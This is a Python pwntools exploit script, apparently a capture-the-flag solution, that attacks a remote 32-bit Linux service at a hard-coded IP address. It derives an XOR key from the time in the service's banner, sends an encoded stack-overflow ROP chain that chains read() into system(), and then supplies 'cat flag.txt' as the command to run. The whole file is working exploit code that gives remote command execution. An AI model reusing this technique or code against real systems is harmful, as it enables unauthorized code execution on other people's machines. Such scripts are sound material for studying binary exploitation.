from pwn import *
from datetime import datetime, timezone

HOST = "143.198.163.4"
PORT = 3000

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

OFFSET = 68
READ_SIZE = 0xA0

READ_PLT   = 0x08049040
SYSTEM_PLT = 0x080490B0
POP3RET    = 0x080493FD      # pop ecx ; pop ebx ; pop ebp ; ret
WRITABLE   = 0x0804C100      # writable area in .bss/.data segment region

def encode_payload(data: bytes, start_key: int) -> bytes:
    buf = bytearray(data)
    key = start_key & 0xffffffff

    for off in range(0, len(buf), 4):
        kb = p32(key)
        n = min(4, len(buf) - off)
        for i in range(n):
            buf[off + i] ^= kb[i]
        key = (key + 1) & 0xffffffff

    return bytes(buf)

def parse_epoch_from_banner(banner: str) -> int:
    for line in banner.splitlines():
        if "Currently the time is:" in line:
            timestr = line.split("Currently the time is: ", 1)[1].strip()
            dt = datetime.strptime(timestr, "%a %b %d %H:%M:%S %Y").replace(tzinfo=timezone.utc)
            return int(dt.timestamp())
    raise ValueError("Could not parse time line")

def build_stage1(epoch_key: int, cmd: bytes) -> bytes:
    # ROP:
    # read(0, WRITABLE, len(cmd))
    # system(WRITABLE)

    rop  = b"A" * OFFSET
    rop += p32(READ_PLT)
    rop += p32(POP3RET)
    rop += p32(0)                 # fd
    rop += p32(WRITABLE)          # buf
    rop += p32(len(cmd))          # count

    rop += p32(SYSTEM_PLT)
    rop += p32(0x41414141)        # dummy return after system
    rop += p32(WRITABLE)          # argument to system()

    rop = rop.ljust(READ_SIZE, b"B")
    return encode_payload(rop, epoch_key)

def main():
    # Simple and explicit
    cmd = b"cat flag.txt\x00"

    io = remote(HOST, PORT)

    banner = io.recvuntil(b"2026\n", timeout=5).decode(errors="ignore")
    print(banner, end="")

    epoch_key = parse_epoch_from_banner(banner)
    stage1 = build_stage1(epoch_key, cmd)

    # First 0xa0 bytes go into vulnerable read() and get decoded/copied onto stack.
    io.send(stage1)

    # Second read() in our ROP chain will consume this raw command string.
    sleep(0.1)
    io.send(cmd)

    out = io.recvall(timeout=5).decode(errors="ignore")
    print(out)

    io.close()

if __name__ == "__main__":
    main()
